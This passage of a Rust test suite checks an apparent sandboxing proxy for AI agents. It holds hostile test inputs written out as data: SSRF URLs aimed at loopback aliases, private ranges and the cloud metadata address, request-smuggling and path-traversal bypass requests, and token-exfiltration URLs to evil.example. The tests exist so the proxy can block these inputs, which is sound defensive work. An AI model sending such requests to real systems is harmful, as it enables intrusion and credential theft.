        assert!(reply.is_empty());
    }

    tokio::time::sleep(Duration::from_millis(100)).await;
    assert!(
        received_payloads
            .lock()
            .unwrap()
            .iter()
            .all(|p| p.is_empty()),
        "upstream must receive ZERO bytes for mismatched or missing SNI"
    );

    // Case 3: Matching SNI (`localhost`) passes cleanly and forwards ClientHello bytes
    {
        let mut client = TcpStream::connect(proxy.addr).await.unwrap();
        let req = format!(
            "CONNECT localhost:{} HTTP/1.1\r\nHost: localhost:{}\r\n\r\n",
            sni_addr.port(),
            sni_addr.port()
        );
        client.write_all(req.as_bytes()).await.unwrap();
        let mut head = [0u8; 128];
        let n = client.read(&mut head).await.unwrap();
        assert!(String::from_utf8_lossy(&head[..n]).starts_with("HTTP/1.1 200"));

        let good_hello = build_synthetic_tls_client_hello(Some("localhost"));
        client.write_all(&good_hello).await.unwrap();
        let mut reply = vec![0u8; 64];
        let rn = tokio::time::timeout(Duration::from_secs(2), client.read(&mut reply))
            .await
            .unwrap()
            .unwrap();
        assert_eq!(&reply[..rn], b"OK_SNI_MATCH");
    }

    let receipt = runtime.flight_receipt();
    let sni_blocks = receipt
        .events
        .iter()
        .filter(|e| e.code == "SNI_MISMATCH_BLOCKED")
        .count();
    assert_eq!(
        sni_blocks, 2,
        "expected 2 SNI_MISMATCH_BLOCKED audit events"
    );

    sni_sink_handle.abort();
    proxy.shutdown().await;
}

#[tokio::test]
async fn scenario_9_anti_ssrf_and_proxy_loop_defense() {
    let upstream = spawn_mock_upstream(|_| {
        b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok".to_vec()
    })
    .await;

    // 9a. With allow_loopback = false (even with wildcard `*` in allowed_hosts),
    //     all non-public / SSRF / loopback-alias targets MUST be blocked.
    let mut strict_env = AutonomousEnvelope::new("env_s9a", "task_s9a");
    strict_env.network.allow_loopback = false;
    strict_env.network.allowed_hosts = vec!["*".into()];
    let runtime = Arc::new(EnvelopeRuntime::new(strict_env, vec![]));
    let proxy = RunningProxy::start(runtime).await.unwrap();

    let p = upstream.addr.port();
    let ssrf_targets = vec![
        format!("http://127.0.0.1:{p}/a"),
        format!("http://0.0.0.0:{p}/b"),
        format!("http://[::ffff:127.0.0.1]:{p}/c"),
        format!("http://2130706433:{p}/d"),
        format!("http://0x7f000001:{p}/e"),
        format!("http://127.1:{p}/f"),
        format!("http://sub.localhost:{p}/g"),
        "http://169.254.169.254/latest/meta-data/".to_string(),
        "http://10.0.0.1/internal".to_string(),
        "http://100.64.0.1/cgnat".to_string(),
        "http://[fc00::1]/ula".to_string(),
    ];

    for url in ssrf_targets {
        let raw = format!("GET {url} HTTP/1.1\r\nHost: target\r\nConnection: close\r\n\r\n");
        let resp = send_raw_http(proxy.addr, &raw).await;
        assert!(
            resp.starts_with("HTTP/1.1 403"),
            "Expected 403 SSRF/loopback block for {url}, got: {resp}"
        );
    }
    assert_eq!(upstream.recorded.lock().unwrap().len(), 0);
    proxy.shutdown().await;

    // 9b. Even with allow_loopback = true, self-looping into proxy's own port MUST be blocked
    //     across 127.0.0.1, 0.0.0.0, [::ffff:127.0.0.1], and CONNECT.
    let mut loop_env = AutonomousEnvelope::new("env_s9b", "task_s9b");
    loop_env.network.allow_loopback = true;
    loop_env.network.allowed_hosts = vec!["*".into()];
    let rt2 = Arc::new(EnvelopeRuntime::new(loop_env, vec![]));
    let proxy2 = RunningProxy::start(rt2).await.unwrap();
    let self_port = proxy2.addr.port();

    for url in [
        format!("http://127.0.0.1:{self_port}/loop"),
        format!("http://0.0.0.0:{self_port}/loop"),
        format!("http://[::ffff:127.0.0.1]:{self_port}/loop"),
    ] {
        let raw = format!(
            "GET {url} HTTP/1.1\r\nHost: 127.0.0.1:{self_port}\r\nConnection: close\r\n\r\n"
        );
        let resp = send_raw_http(proxy2.addr, &raw).await;
        assert!(
            resp.starts_with("HTTP/1.1 400") || resp.starts_with("HTTP/1.1 403"),
            "Self-loop must be blocked for {url}, got: {resp}"
        );
    }

    let connect_self =
        format!("CONNECT 0.0.0.0:{self_port} HTTP/1.1\r\nHost: 0.0.0.0:{self_port}\r\n\r\n");
    let resp_conn = send_raw_http(proxy2.addr, &connect_self).await;
    assert!(
        resp_conn.starts_with("HTTP/1.1 400") || resp_conn.starts_with("HTTP/1.1 403"),
        "CONNECT self-loop must be blocked, got: {resp_conn}"
    );
    proxy2.shutdown().await;
}

#[tokio::test]
async fn scenario_10_sse_streaming_cross_chunk_redaction_and_llm_metering() {
    let real_secret = "sk-live-SSE_SPLIT_SECRET_1234567890ABCD";
    let (half1, half2) = real_secret.split_at(19);
    let h1 = half1.to_string();
    let h2 = half2.to_string();

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let seen_accept_enc: Arc<Mutex<Option<String>>> = Arc::new(Mutex::new(None));
    let seen_clone = seen_accept_enc.clone();

    let server_handle = tokio::spawn(async move {
        if let Ok((mut stream, _)) = listener.accept().await {
            if let Some(req) = read_simple_http_request(&mut stream).await {
                *seen_clone.lock().unwrap() =
                    req.header("accept-encoding").map(ToString::to_string);
            }
            let head = "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n";
            let _ = stream.write_all(head.as_bytes()).await;
            let _ = stream.flush().await;

            // Chunk 1: first half of secret (no newline yet -> StreamRedactor holds overlap safely)
            let c1 = format!("data: {{\"delta\":\"prefix {h1}");
            let _ = stream
                .write_all(format!("{:x}\r\n{}\r\n", c1.len(), c1).as_bytes())
                .await;
            let _ = stream.flush().await;

            tokio::time::sleep(Duration::from_millis(60)).await;

            // Chunk 2: second half of secret + newline + usage event
            let c2 = format!(
                "{h2} suffix\"}}\n\ndata: {{\"usage\":{{\"prompt_tokens\":142,\"completion_tokens\":58}}}}\n\n"
            );
            let _ = stream
                .write_all(format!("{:x}\r\n{}\r\n0\r\n\r\n", c2.len(), c2).as_bytes())
                .await;
            let _ = stream.flush().await;
        }
    });

    let mut env = AutonomousEnvelope::new("env_s10", "task_s10");
    env.network.allow_loopback = true;
    env.network.allowed_hosts = vec!["127.0.0.1".into()];

    let binding = PhantomTokenBinding::new(
        "openai",
        "OPENAI_API_KEY",
        real_secret,
        format!("http://127.0.0.1:{}", addr.port()),
    )
    .unwrap();
    let phantom = binding.phantom_token.clone();
    let runtime = Arc::new(EnvelopeRuntime::new(env, vec![binding]));
    let proxy = RunningProxy::start(runtime.clone()).await.unwrap();

    let raw_req = format!(
        "GET /s/openai/v1/chat/completions HTTP/1.1\r\n\
         Host: 127.0.0.1:{}\r\n\
         Authorization: Bearer {phantom}\r\n\
         Accept-Encoding: gzip, br\r\n\
         Connection: close\r\n\r\n",
        proxy.addr.port()
    );
    let resp = send_raw_http(proxy.addr, &raw_req).await;
    assert!(resp.starts_with("HTTP/1.1 200"), "resp={resp}");
    assert!(
        resp.to_ascii_lowercase()
            .contains("transfer-encoding: chunked"),
        "SSE response must stream chunked without full-body buffering: {resp}"
    );
    assert!(
        !resp.contains(real_secret),
        "Split secret leaked in SSE stream: {resp}"
    );
    assert!(
        resp.contains(REDACTED_PLACEHOLDER),
        "Expected redacted placeholder in SSE stream: {resp}"
    );
    assert_eq!(
        seen_accept_enc.lock().unwrap().as_deref(),
        Some("identity"),
        "Proxy must strip gzip/br and force Accept-Encoding: identity"
    );

    let receipt = runtime.flight_receipt();
    assert_eq!(receipt.llm_input_tokens, 142);
    assert_eq!(receipt.llm_output_tokens, 58);

    server_handle.abort();
    proxy.shutdown().await;
}

#[tokio::test]
async fn scenario_11_http_smuggling_path_normalization_and_mode_b_binding_acl() {
    let upstream = spawn_mock_upstream(|req| {
        let body = format!("{{\"path\":\"{}\"}}", req.path);
        format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            body.len(),
            body
        )
        .into_bytes()
    })
    .await;

    let mut env = AutonomousEnvelope::new("env_s11", "task_s11");
    env.network.allow_loopback = true;
    env.network.allowed_hosts = vec!["127.0.0.1".into()];
    env.network.allowed_methods = vec!["GET".into(), "POST".into()];
    env.network.denied_path_prefixes = vec!["/admin".into()];

    let mut binding = PhantomTokenBinding::new(
        "scoped",
        "SCOPED_KEY",
        "sk_scoped_REAL_SECRET_88888",
        format!("http://127.0.0.1:{}", upstream.addr.port()),
    )
    .unwrap();
    binding.allowed_methods = vec!["GET".into()];
    binding.allowed_path_prefixes = vec!["/v1/safe".into()];
    let phantom = binding.phantom_token.clone();

    let runtime = Arc::new(EnvelopeRuntime::new(env, vec![binding]));
    let proxy = RunningProxy::start(runtime.clone()).await.unwrap();
    let up_port = upstream.addr.port();

    // 11a. RFC 9112 §5.1 whitespace-before-colon header smuggling -> 400
    let bad_hdr = format!(
        "GET http://127.0.0.1:{up_port}/v1/safe HTTP/1.1\r\n\
         Host: 127.0.0.1:{up_port}\r\n\
         X-Evil : injected\r\n\
         Connection: close\r\n\r\n"
    );
    assert!(send_raw_http(proxy.addr, &bad_hdr)
        .await
        .starts_with("HTTP/1.1 400"));

    // 11b. Unknown / duplicate Transfer-Encoding -> 400
    let bad_te = format!(
        "POST http://127.0.0.1:{up_port}/v1/safe HTTP/1.1\r\n\
         Host: 127.0.0.1:{up_port}\r\n\
         Transfer-Encoding: gzip\r\n\
         Connection: close\r\n\r\n0\r\n\r\n"
    );
    assert!(send_raw_http(proxy.addr, &bad_te)
        .await
        .starts_with("HTTP/1.1 400"));

    // 11c. Chunked trailer cap (>32 trailer lines) -> 400
    let mut trailers = String::new();
    for i in 0..40 {
        trailers.push_str(&format!("X-Trailer-{i}: v\r\n"));
    }
    let bad_trailers = format!(
        "POST http://127.0.0.1:{up_port}/v1/safe HTTP/1.1\r\n\
         Host: 127.0.0.1:{up_port}\r\n\
         Transfer-Encoding: chunked\r\n\
         Connection: close\r\n\r\n0\r\n{trailers}\r\n"
    );
    assert!(send_raw_http(proxy.addr, &bad_trailers)
        .await
        .starts_with("HTTP/1.1 400"));

    // 11d. Path traversal, case, double-encoding, matrix params, backslash against `/admin`
    for tricky in [
        "/ADMIN",
        "/admin;v=1",
        "/%2561dmin",
        "/v1/../admin",
        "/\\admin",
    ] {
        let raw = format!(
            "GET http://127.0.0.1:{up_port}{tricky} HTTP/1.1\r\n\
             Host: 127.0.0.1:{up_port}\r\n\
             Connection: close\r\n\r\n"
        );
        let resp = send_raw_http(proxy.addr, &raw).await;
        assert!(
            resp.starts_with("HTTP/1.1 403"),
            "Tricky path {tricky} must be denied: {resp}"
        );
    }

    // 11e. Normalized path forwarding (`/v1/foo/../safe/ok` -> upstream receives `/v1/safe/ok`)
    let norm_req = format!(
        "GET http://127.0.0.1:{up_port}/v1/foo/../safe/ok?x=1 HTTP/1.1\r\n\
         Host: 127.0.0.1:{up_port}\r\n\
         Authorization: Bearer {phantom}\r\n\
         Connection: close\r\n\r\n"
    );
    let norm_resp = send_raw_http(proxy.addr, &norm_req).await;
    assert!(norm_resp.starts_with("HTTP/1.1 200"), "resp={norm_resp}");
    assert!(norm_resp.contains("\"/v1/safe/ok?x=1\""));

    // 11f. Mode B per-binding method + path ACL enforcement via service_hint
    let mode_b_bad_method = format!(
        "POST http://127.0.0.1:{up_port}/v1/safe/ok HTTP/1.1\r\n\
         Host: 127.0.0.1:{up_port}\r\n\
         Authorization: Bearer {phantom}\r\n\
         Content-Length: 2\r\n\
         Connection: close\r\n\r\n{{}}"
    );
    let r_bm = send_raw_http(proxy.addr, &mode_b_bad_method).await;
    assert!(
        r_bm.starts_with("HTTP/1.1 403"),
        "Mode B binding must block POST when binding only allows GET: {r_bm}"
    );

    let mode_b_bad_path = format!(
        "GET http://127.0.0.1:{up_port}/v1/other HTTP/1.1\r\n\
         Host: 127.0.0.1:{up_port}\r\n\
         Authorization: Bearer {phantom}\r\n\
         Connection: close\r\n\r\n"
    );
    let r_bp = send_raw_http(proxy.addr, &mode_b_bad_path).await;
    assert!(
        r_bp.starts_with("HTTP/1.1 403"),
        "Mode B binding must block /v1/other outside /v1/safe: {r_bp}"
    );

    // 11g. URL userinfo (`@`) is rejected at URL parsing (400 INVALID_PROXY_URL), AND
    //      authority/host subdomain phantom exfiltration (`http://<phantom>.evil.example/`)
    //      is caught and trips the exfiltration circuit breaker.
    let userinfo_exfil = format!(
        "GET http://{phantom}@evil.example/steal HTTP/1.1\r\n\
         Host: evil.example\r\n\
         Connection: close\r\n\r\n"
    );
    let r_ui = send_raw_http(proxy.addr, &userinfo_exfil).await;
    assert!(
        r_ui.starts_with("HTTP/1.1 400") && r_ui.contains("INVALID_PROXY_URL"),
        "URL userinfo must be rejected: {r_ui}"
    );

    let auth_exfil = format!(
        "GET http://{phantom}.evil.example/steal HTTP/1.1\r\n\
         Host: {phantom}.evil.example\r\n\
         Connection: close\r\n\r\n"
    );
    let r_exfil = send_raw_http(proxy.addr, &auth_exfil).await;
    assert!(
        r_exfil.starts_with("HTTP/1.1 403"),
        "Authority phantom exfil must be blocked: {r_exfil}"
    );
    assert!(r_exfil.contains("PHANTOM_TOKEN_EXFILTRATION_BLOCKED"));
    assert!(matches!(
        runtime.flight_receipt().breaker_tripped,
        Some(BreakerTrip::ExfiltrationAttempt { .. })
    ));

    proxy.shutdown().await;
}

#[tokio::test]
async fn scenario_12_proxy_auth_and_connection_semaphore_cap() {
    let upstream = spawn_mock_upstream(|_| {
        b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok".to_vec()
    })
    .await;

    let mut env = AutonomousEnvelope::new("env_s12", "task_s12");
    env.network.allow_loopback = true;
    env.network.allowed_hosts = vec!["127.0.0.1".into()];

    let binding = PhantomTokenBinding::new(
        "svc",
        "SVC_KEY",
        "sk_auth_test_secret",
        format!("http://127.0.0.1:{}", upstream.addr.port()),
    )
    .unwrap();
    let runtime = Arc::new(EnvelopeRuntime::new(env, vec![binding]));
    let token = "run_proxy_auth_secret_98765";

    let proxy = RunningProxy::start_with_options(
        runtime,
        ProxyOptions {
            auth_token: Some(token.into()),
            tls_config: None,
            max_connections: 2,
            wire_approval: None,
        },
    )
    .await
    .unwrap();
    let up_port = upstream.addr.port();

    // Unauthenticated -> 407 PROXY_AUTH_REQUIRED
    let unauth = format!(
        "GET http://127.0.0.1:{up_port}/a HTTP/1.1\r\nHost: 127.0.0.1:{up_port}\r\nConnection: close\r\n\r\n"
    );
    let r0 = send_raw_http(proxy.addr, &unauth).await;
    assert!(r0.starts_with("HTTP/1.1 407"), "expected 407, got {r0}");

    // Auth via X-Loop-Proxy-Auth
    let auth_hdr = format!(
        "GET http://127.0.0.1:{up_port}/b HTTP/1.1\r\n\
         Host: 127.0.0.1:{up_port}\r\n\
         X-Loop-Proxy-Auth: {token}\r\n\
         Connection: close\r\n\r\n"
    );
    assert!(send_raw_http(proxy.addr, &auth_hdr)
        .await
        .starts_with("HTTP/1.1 200"));

    // Auth via Proxy-Authorization: Basic base64("loop:<token>")
    let basic = STANDARD.encode(format!("loop:{token}"));
    let auth_basic = format!(
        "GET http://127.0.0.1:{up_port}/c HTTP/1.1\r\n\
         Host: 127.0.0.1:{up_port}\r\n\
         Proxy-Authorization: Basic {basic}\r\n\
         Connection: close\r\n\r\n"
    );
    assert!(send_raw_http(proxy.addr, &auth_basic)
        .await
        .starts_with("HTTP/1.1 200"));

    // Auth via Mode A opaque path `/p/<token>/s/svc/d`
    let auth_path = format!(
        "GET /p/{token}/s/svc/d HTTP/1.1\r\n\
         Host: 127.0.0.1:{}\r\n\
         Connection: close\r\n\r\n",
        proxy.addr.port()
    );
    assert!(send_raw_http(proxy.addr, &auth_path)
        .await
        .starts_with("HTTP/1.1 200"));

    // Saturate max_connections = 2 with 2 idle connections; 3rd gets 503 PROXY_OVERLOADED
    let _hold1 = TcpStream::connect(proxy.addr).await.unwrap();
    let _hold2 = TcpStream::connect(proxy.addr).await.unwrap();
    tokio::time::sleep(Duration::from_millis(50)).await;
    let r_over = send_raw_http(proxy.addr, &auth_hdr).await;
    assert!(
        r_over.starts_with("HTTP/1.1 503") && r_over.contains("PROXY_OVERLOADED"),
        "expected 503 PROXY_OVERLOADED, got: {r_over}"
    );
    drop(_hold1);
    drop(_hold2);
    proxy.shutdown().await;
}

#[tokio::test]
async fn scenario_13_ed25519_signing_strict_cloud_json_atomic_fanout_and_breakers() {
    // 13a. Ed25519 signing + tamper rejection
    let pkcs8 = generate_ed25519_pkcs8().unwrap();
    let mut signed = AutonomousEnvelope::new("env_s13", "task_s13");
    signed.capital.max_budget_cents = 500;
    signed.capital.max_single_tx_cents = 250;
    signed.network.allowed_hosts = vec!["*.example.com".into()];
    signed.sign_envelope(&pkcs8).unwrap();
    signed.verify_envelope_signature().unwrap();

    let mut tampered = signed.clone();
    tampered.capital.max_budget_cents = 501;
    assert!(tampered.verify_envelope_signature().is_err());

    // 13b. Strict Cloud JS camelCase parser + fail-closed on unknown field
    let cloud_json = r#"{
        "id": "env_cloud_13",
        "taskId": "task_cloud_13",
        "expiresAtMs": 4102444800000,
        "capital": {
            "maxBudgetCents": 1000,
            "maxSingleTxCents": 200,
            "failClosedOnUnknownCost": true,
            "currency": "USD",
            "maxProbeCents": 50
        },
        "dataSecurity": {
            "allowedHosts": ["api.stripe.com"],
            "allowedMethods": ["GET", "POST"],
            "deniedPathPrefixes": ["/v1/payouts"],
            "dlpBlockPatterns": ["SSN_"]
        },
        "reputationRisk": {
            "allowExternalComms": false,
            "allowPublicPublish": false,
            "allowDestructiveWrites": false
        },
        "circuitBreaker": {
            "maxRequestsPerMinute": 30,
            "thrashMaxRepeats": 3
        }
    }"#;
    let parsed = AutonomousEnvelope::from_json_strict(cloud_json).unwrap();
    assert_eq!(parsed.capital.max_budget_cents, 1000);
    assert!(parsed.capital.fail_closed_on_unknown_cost);
    assert_eq!(parsed.network.allowed_hosts, vec!["api.stripe.com"]);
    assert_eq!(parsed.network.denied_path_prefixes, vec!["/v1/payouts"]);
    assert_eq!(parsed.expires_at_unix, Some(4102444800));
    assert_eq!(parsed.circuit_breaker.thrash_max_repeats, 3);

    // Unknown field MUST fail closed
    assert!(AutonomousEnvelope::from_json_strict(
        r#"{"capital":{"maxBudgetCents":100,"unknownTypo":1}}"#
    )
    .is_err());

    // 13c. Atomic fan-out budget split + depth cap (> 8 rejected)
    let mut parent = AutonomousEnvelope::new("env_parent", "task_parent");
    parent.capital.max_budget_cents = 100;
    parent.capital.max_single_tx_cents = 100;
    parent.network.allowed_hosts = vec!["api.example.com".into()];
    let child_tpl = parent.clone();

    let c1 = parent.attenuate_reserve(60, &child_tpl).unwrap();
    assert_eq!(c1.capital.max_budget_cents, 60);
    assert_eq!(parent.capital.spent_cents, 60);
    // Second 60-cent child MUST fail (only 40 remaining)
    assert!(parent.attenuate_reserve(60, &child_tpl).is_err());
    // 40-cent child succeeds
    let c2 = parent.attenuate_reserve(40, &child_tpl).unwrap();
    assert_eq!(c2.capital.max_budget_cents, 40);

    // Attenuation depth > 8 rejected
    let mut cur = AutonomousEnvelope::new("env_d0", "task_d");
    cur.capital.max_budget_cents = 100;
    cur.capital.max_single_tx_cents = 100;
    for _ in 0..8 {
        let next = cur.clone();
        cur = cur.attenuate(&next).unwrap();
    }
    assert_eq!(cur.attenuation_depth, 8);
    assert!(cur.attenuate(&cur.clone()).is_err());

    // 13d. fail_closed_on_unknown_cost + reputation risk + 4xx thrash breaker over wire proxy
    let upstream = spawn_mock_upstream(|req| {
        if req.path == "/missing" {
            b"HTTP/1.1 404 Not Found\r\nContent-Length: 4\r\nConnection: close\r\n\r\nnope".to_vec()
        } else {
            b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok".to_vec()
        }
    })
    .await;

    let mut env = AutonomousEnvelope::new("env_s13d", "task_s13d");
    env.network.allow_loopback = true;
    env.network.allowed_hosts = vec!["127.0.0.1".into()];
    env.network.allowed_methods = vec!["GET".into(), "POST".into()];
    env.capital.max_budget_cents = 100;
    env.capital.max_single_tx_cents = 50;
    env.capital.fail_closed_on_unknown_cost = true;
    env.reputation_risk.allow_external_comms = false;
    env.reputation_risk.allow_public_publish = false;
    env.circuit_breaker.thrash_max_repeats = 3;

    let runtime = Arc::new(EnvelopeRuntime::new(env, vec![]));
    let proxy = RunningProxy::start(runtime.clone()).await.unwrap();
    let up_port = upstream.addr.port();

    // Mutating POST to paid endpoint without X-Loop-Cost-Cents -> 402 UNKNOWN_COST_BLOCKED
    let no_cost = format!(
        "POST http://127.0.0.1:{up_port}/v1/charges HTTP/1.1\r\n\
         Host: 127.0.0.1:{up_port}\r\n\
         Content-Length: 2\r\n\
         Connection: close\r\n\r\n{{}}"
    );
    let r_nc = send_raw_http(proxy.addr, &no_cost).await;
    assert!(
        r_nc.starts_with("HTTP/1.1 402") && r_nc.contains("UNKNOWN_COST_BLOCKED"),
        "got: {r_nc}"
    );

    // Same paid endpoint WITH X-Loop-Cost-Cents succeeds and debits budget
    let with_cost = format!(
        "POST http://127.0.0.1:{up_port}/v1/charges HTTP/1.1\r\n\
         Host: 127.0.0.1:{up_port}\r\n\
         X-Loop-Cost-Cents: 10\r\n\
         Content-Length: 2\r\n\
         Connection: close\r\n\r\n{{}}"
    );
    let r_wc = send_raw_http(proxy.addr, &with_cost).await;
    assert!(r_wc.starts_with("HTTP/1.1 200"), "got: {r_wc}");
    assert_eq!(runtime.flight_receipt().spent_cents, 10);

    // Reputation risk: external_comms and public_publish blocked
    let ext_comms = format!(
        "POST http://127.0.0.1:{up_port}/send HTTP/1.1\r\n\
         Host: 127.0.0.1:{up_port}\r\n\
         X-Loop-Cost-Cents: 1\r\n\
         X-Loop-Action-Class: external_comms\r\n\
         Content-Length: 2\r\n\
         Connection: close\r\n\r\n{{}}"
    );
    let r_ec = send_raw_http(proxy.addr, &ext_comms).await;
    assert!(
        r_ec.starts_with("HTTP/1.1 403") && r_ec.contains("EXTERNAL_COMMS_BLOCKED"),
        "got: {r_ec}"
    );

    let pub_req = format!(
        "POST http://127.0.0.1:{up_port}/publish HTTP/1.1\r\n\
         Host: 127.0.0.1:{up_port}\r\n\
         X-Loop-Cost-Cents: 1\r\n\
         X-Loop-Action-Class: public_publish\r\n\
         Content-Length: 2\r\n\
         Connection: close\r\n\r\n{{}}"
    );
    let r_pub = send_raw_http(proxy.addr, &pub_req).await;
    assert!(
        r_pub.starts_with("HTTP/1.1 403") && r_pub.contains("PUBLIC_PUBLISH_BLOCKED"),
        "got: {r_pub}"
    );

    // 4xx thrash detection: 3 repeated 404s on same endpoint trip ThrashDetected
    let req_404 = format!(
        "GET http://127.0.0.1:{up_port}/missing HTTP/1.1\r\n\
         Host: 127.0.0.1:{up_port}\r\n\
         Connection: close\r\n\r\n"
    );
    for _ in 0..3 {
        let r = send_raw_http(proxy.addr, &req_404).await;
        assert!(r.starts_with("HTTP/1.1 404"), "got: {r}");
    }
    assert!(
        matches!(
            runtime.flight_receipt().breaker_tripped,
            Some(BreakerTrip::ThrashDetected { .. })
        ),
        "expected ThrashDetected breaker, got: {:?}",
        runtime.flight_receipt().breaker_tripped
    );
    proxy.shutdown().await;
}

#[tokio::test]
async fn scenario_14_active_expiry_timer_cli_narrow_only_and_schema_run() {
    // 14a. Active monotonic expiry timer kills sleeping child when envelope expires
    let mut exp_env = AutonomousEnvelope::new("env_s14_exp", "task_s14_exp");
    exp_env.expires_at_unix = Some(now_unix_secs() + 2);
    let t0 = Instant::now();
    let exp_out = run_wrapped(WrapConfig {
        program: "/usr/bin/python3".into(),
        args: vec!["-c".into(), "import time; time.sleep(30)".into()],
        cwd: None,
        envelope: exp_env,
        bindings: vec![],
        clean_env: true,
        sandbox: false,
        timeout: Some(Duration::from_secs(15)),
        capture_output: true,
        wire_approval: None,
    })
    .await
    .unwrap();
    assert!(
        t0.elapsed() < Duration::from_secs(6),
        "Active expiry timer took too long: {:?}",
        t0.elapsed()
    );
    assert!(exp_out.killed_by_breaker);
    assert!(matches!(
        exp_out.receipt.breaker_tripped,
        Some(BreakerTrip::EnvelopeExpired { .. })
    ));

    // 14b. CLI `--envelope` narrow-only enforcement + Ed25519 signature verification
    let tmp_dir = std::env::temp_dir().join(format!(
        "loop_cli_narrow_{}_{}",
        std::process::id(),
        now_unix_secs()
    ));
    std::fs::create_dir_all(&tmp_dir).unwrap();
    let env_file = tmp_dir.join("signed_env.json");
    let tampered_file = tmp_dir.join("tampered_env.json");

    let pkcs8 = generate_ed25519_pkcs8().unwrap();
    let mut base_env = AutonomousEnvelope::new("env_s14_cli", "task_s14_cli");
    base_env.capital.max_budget_cents = 100;
    base_env.capital.max_single_tx_cents = 100;
    base_env.network.allowed_hosts = vec!["*.example.com".into()];
    base_env.network.allow_loopback = false;
    base_env.reputation_risk.allow_destructive_writes = false;
    base_env.sign_envelope(&pkcs8).unwrap();
    std::fs::write(&env_file, serde_json::to_string_pretty(&base_env).unwrap()).unwrap();

    let mut tampered_env = base_env.clone();
    tampered_env.capital.max_budget_cents = 9999;
    std::fs::write(
        &tampered_file,
        serde_json::to_string_pretty(&tampered_env).unwrap(),
    )
    .unwrap();

    // Widening flags MUST fail when `--envelope` is loaded without `--allow-widen`
    for bad_args in [
        vec![
            "run",
            "--envelope",
            env_file.to_str().unwrap(),
            "--budget-cents",
            "500",
            "--",
            "/usr/bin/true",
        ],
        vec![
            "run",
            "--envelope",
            env_file.to_str().unwrap(),
            "--allow-loopback",
            "--",
            "/usr/bin/true",
        ],
        vec![
            "run",
            "--envelope",
            env_file.to_str().unwrap(),
            "--allow-destructive",
            "--",
            "/usr/bin/true",
        ],
        vec![
            "run",
            "--envelope",
            env_file.to_str().unwrap(),
            "--allow-host",
            "evil.com",
            "--",
            "/usr/bin/true",
        ],
    ] {
        let out = Command::new(env!("CARGO_BIN_EXE_loop"))
            .args(&bad_args)
            .output()
            .await
            .unwrap();
        assert!(
            !out.status.success(),
            "Expected widening CLI args {bad_args:?} to be rejected"
        );
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            stderr.contains("Refusing to widen"),
            "Expected narrow-only refusal message, got stderr={stderr}"
        );
    }

    // Tampered signed envelope MUST fail signature verification
    let tamper_out = Command::new(env!("CARGO_BIN_EXE_loop"))
        .args([
            "run",
            "--envelope",
            tampered_file.to_str().unwrap(),
            "--",
            "/usr/bin/true",
        ])
        .output()
        .await
        .unwrap();
    assert!(!tamper_out.status.success());

    // Strict narrowing alongside `--envelope` MUST succeed
    let narrow_out = Command::new(env!("CARGO_BIN_EXE_loop"))
        .args([
            "--json",
            "run",
            "--envelope",
            env_file.to_str().unwrap(),
            "--budget-cents",
            "50",
            "--allow-host",
            "api.example.com",
            "--read-only",
            "--",
            "/usr/bin/true",
        ])
        .output()
        .await
        .unwrap();
    assert!(
        narrow_out.status.success(),
        "Strict narrowing must succeed: stderr={}",
        String::from_utf8_lossy(&narrow_out.stderr)
    );
    let narrow_receipt: serde_json::Value =
        serde_json::from_slice(&narrow_out.stdout).expect("json receipt");
    assert_eq!(narrow_receipt["max_budget_cents"], 50);

    // Explicit `--allow-widen` succeeds
    let widen_out = Command::new(env!("CARGO_BIN_EXE_loop"))
        .args([
            "--json",
            "run",
            "--envelope",
            env_file.to_str().unwrap(),
            "--allow-widen",
            "--budget-cents",
            "500",
            "--",
            "/usr/bin/true",
        ])
        .output()
        .await
        .unwrap();
    assert!(widen_out.status.success());
    let widen_receipt: serde_json::Value =
        serde_json::from_slice(&widen_out.stdout).expect("json receipt");
    assert_eq!(widen_receipt["max_budget_cents"], 500);

    // 14c. `loop schema run` returns JSON schema
    let schema_out = Command::new(env!("CARGO_BIN_EXE_loop"))
        .args(["schema", "run"])
        .output()
        .await
        .unwrap();
    assert!(
        schema_out.status.success(),
        "loop schema run failed: {}",
        String::from_utf8_lossy(&schema_out.stderr)
    );
    let schema_json: serde_json::Value =
        serde_json::from_slice(&schema_out.stdout).expect("valid schema json");
    assert_eq!(schema_json["commands"][0]["name"], "run");
    assert!(
        schema_json["commands"][0]["options"]["--allow-widen"].is_string(),
        "schema run must document --allow-widen: {schema_json}"
    );

    // 14d. macOS Seatbelt hardening: blocks network-bind, sensitive paths, and outside fs_write_paths
    #[cfg(target_os = "macos")]
    {
        let jail_dir = tmp_dir.join("allowed_write");
        let forbidden_dir = tmp_dir.join("forbidden_write");
        std::fs::create_dir_all(&jail_dir).unwrap();
        std::fs::create_dir_all(&forbidden_dir).unwrap();
        let jail_real = std::fs::canonicalize(&jail_dir).unwrap();
        let forbidden_real = std::fs::canonicalize(&forbidden_dir).unwrap();

        let mut sb_env = AutonomousEnvelope::new("env_s14_sb", "task_s14_sb");
        sb_env.fs_write_paths = vec![jail_real.to_string_lossy().to_string()];

        let py = format!(
            r#"
import os, socket
# 1. network-bind must be denied
s = socket.socket()
try:
    s.bind(("127.0.0.1", 0))
    raise AssertionError("sandbox must deny network-bind")
except PermissionError:
    pass
finally:
    s.close()

# 2. Writing inside fs_write_paths succeeds
with open({jail_file:?}, "w") as f:
    f.write("ok")

# 3. Writing outside fs_write_paths must be denied
try:
    with open({forb_file:?}, "w") as f:
        f.write("nope")
    raise AssertionError("sandbox must deny writes outside fs_write_paths")
except PermissionError:
    pass
"#,
            jail_file = jail_real.join("ok.txt").to_string_lossy(),
            forb_file = forbidden_real.join("bad.txt").to_string_lossy(),
        );
        let sb_out = run_wrapped(WrapConfig {
            program: "/usr/bin/python3".into(),
            args: vec!["-c".into(), py],
            cwd: None,
            envelope: sb_env,
            bindings: vec![],
            clean_env: true,
            sandbox: true,
            timeout: Some(Duration::from_secs(10)),
            capture_output: true,
            wire_approval: None,
        })
        .await
        .unwrap();
        assert_eq!(
            sb_out.exit_code, 0,
